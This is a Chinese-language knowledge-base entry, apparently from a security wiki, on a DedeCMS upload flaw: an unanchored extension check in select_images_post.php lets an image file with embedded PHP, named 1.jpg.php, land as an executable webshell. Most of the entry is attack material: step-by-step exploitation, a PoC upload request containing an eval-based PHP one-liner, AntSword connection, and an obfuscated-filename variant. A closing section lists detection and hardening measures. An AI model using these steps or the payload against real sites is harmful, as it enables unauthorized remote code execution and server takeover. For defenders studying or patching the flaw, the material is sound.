---
id: web-generic-file-upload-dedecms-select-images-post-double-extension
title: DedeCMS 文章图片上传 select_images_post.php 扩展校验只要求文件名含 .jpg：图片马以 1.jpg.php 落地 getshell
type: scenario
domain: web
path: web/generic/file-upload
technique: dedecms-select-images-post-image-extension-bypass
tags:
- dedecms
- php
- file-upload
- double-extension
- image-shell
- webshell
- web
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V906
  verified_at: '2026-11-17T14:03:15+08:00'
  notes: 已对照原文前台文件上传一节与图33-40核对：图34 shell.php被Not Admin Upload filetype not allow拦截、图35 shell.jpg.p*hp被Upload filetype not allow(getimagesize)拦截、图36图片马.jpg、图38 1.jpg.php经CKEditor dialog上传成功回显/uploads/allimg/210508/1-21050R00946461.php、图39-40蚁剑+phpinfo；未锚定jpg|gif|png正则、图片马与双扩展描述与原文代码一致；与库内dedecms content-check/v6-file-manager等卡不同链；未验证点：原文未解释dialog入口DEDEADMIN上下文细节
url: /docs/web/generic/file-upload/web-generic-file-upload-dedecms-select-images-post-double-extension/
draft: false
kb_aliases:
- DedeCMS 前台文件上传
- select_images_post.php
- 图片马 getshell
- 1.jpg.php 上传
- 织梦上传漏洞
---

## 一句话结论

DedeCMS 会员发文编辑器的图片上传处理文件 `/include/dialog/select_images_post.php` 只用未锚定的 `preg_match("#\.(jpg|gif|png)#i", $imgfile_name)` 判断文件名中**是否出现过**图片扩展名，之后按原文件名保存；把带合法图片头的 PHP 一句话命名为 `1.jpg.php`（Content-Type 用 image/jpeg）上传，即可在 `uploads/allimg/` 落地可解析的 `.php` 文件，蚁剑连接拿 shell。

## 原理

- 上传先经过 `/include/uploadsafe.inc.php` 的全局检查：文件名以 `php|pl|cgi|asp|aspx|jsp|...` 结尾或没有点号时，非管理员入口直接 `exit('Not Admin Upload filetype not allow !')`；声明为图片类型时还要求 `getimagesize()` 成功（必须是真实图片）。
- `select_images_post.php` 随后对文件名做 `preg_replace("#[ \r\n\t\*\%\\\/\?><\|\":]{1,}#", '', $imgfile_name)` 去除特殊字符，再用 `preg_match("#\.(".$cfg_imgtype.")#i", $imgfile_name)`（`$cfg_imgtype='jpg|gif|png'`）检查——正则没有 `$` 锚定，只要文件名**任意位置**含 `.jpg/.gif/.png` 即通过。
- 通过检查后按原文件名（或其派生名）写入 `uploads/allimg/`；最终扩展名仍取原始文件名，因此 `1.jpg.php` 会被保存为 `.php`。
- 由于 `getimagesize()` 要求文件是真实图片，直接上传 `<?php ...?>` 会被 `Upload filetype not allow !` 拒绝；正确做法是图片马：`copy 1.jpg/b + shell.php/a 3.jpg`，再把文件名改成 `1.jpg.php`，Content-Type 设为 image/jpeg，图片头通过校验而 PHP 代码位于文件尾部，Apache 解析 .php 时执行。
- 原文代码分析还提出用特殊字符拆分 php 后缀（如 `1.jpg.p\*hp`，经后置过滤删掉 `\`、`*` 后变成 `1.jpg.php`）的绕过思路；其会员入口测试中该混淆被 uploadsafe 拦截，最终打通的是在 CKEditor 图片对话框 `select_images_post.php` 直接使用 `1.jpg.php` + 合法图片内容。

## 触发条件

- 目标开启 DedeCMS 会员发文/图集功能，会员可访问文章编辑器的图片上传对话框（`select_images_post.php`）。
- 上传目录 `uploads/allimg/` 可被 Web 解析 PHP（Apache+PHP 默认如此）。
- 攻击者拥有可发文/上传的会员账号（或管理员账号），能通过图片类型与 getimagesize 检查。

## 利用步骤

1. 准备图片马：`copy 1.jpg/b + shell.php/a 3.jpg`，shell 内容如 `<?php @eval($_POST['cmd']);?>`。
2. 把文件名改为 `1.jpg.php`，Content-Type 用 `image/jpeg`。
3. 登录会员中心 → 内容中心 → 发布文章 → 插入图片 → 上传，Burp 抓包确认请求发往 `/include/dialog/select_images_post.php` 且响应返回 `uploads/allimg/<日期>/...php` 路径。
4. 访问返回的 .php 地址，用蚁剑/菜刀连接（密码 cmd），执行 `phpinfo()` 或命令验证。
5. 若会员入口的 uploadsafe 拦截，改用管理员后台的文章编辑器同一对话框；或按代码分析尝试 `1.jpg.p\*hp` 之类字符剥离变体。

## PoC

```text
POST /DedeCMS/include/dialog/select_images_post.php?CKEditor=body&CKEditorFuncNum=2&langCode=zh-cn HTTP/1.1
Content-Type: multipart/form-data; boundary=...

Content-Disposition: form-data; name="uploaded"; filename="1.jpg.php"
Content-Type: image/jpeg

<JPEG 图片头 + <?php @eval($_POST['cmd']);?>>
```

```text
响应：window.parent.CKEDITOR.tools.callFunction(2, '/DedeCMS/uploads/allimg/210508/1-21050R00946461.php', '')
访问该 .php 并用蚁剑连接，post cmd=phpinfo();
```

## 变体与关联

- 变体：`1.jpg.p\*hp` 依赖特殊字符过滤顺序；双扩展 `1.jpg.php` 依赖未锚定正则；也可尝试 `1.png.php` 等。
- 关联：DedeCMS 后台图集 ZIP 上传的双扩展绕过（album_add）同属“扩展检查只看包含图片后缀”的问题；其他 CMS 图片马上传同理。
- 边界：上传目录禁止 PHP 解析、文件名被强制重命名并规范化扩展名、uploadsafe 对最终扩展名再次校验时失效；需要合法图片头通过 getimagesize。

## 检测与防御

- 检测：uploads/allimg 下出现 .php 文件、图片目录内 PHP 进程访问；上传请求文件名含双扩展或 `.php`。
- 防御：上传目录禁止脚本解析（RemoveHandler/php_flag engine off）；按白名单规范化最终扩展名并重命名；服务端二次校验 MIME 与文件内容；图片重新编码去除附加数据；限制会员上传权限。
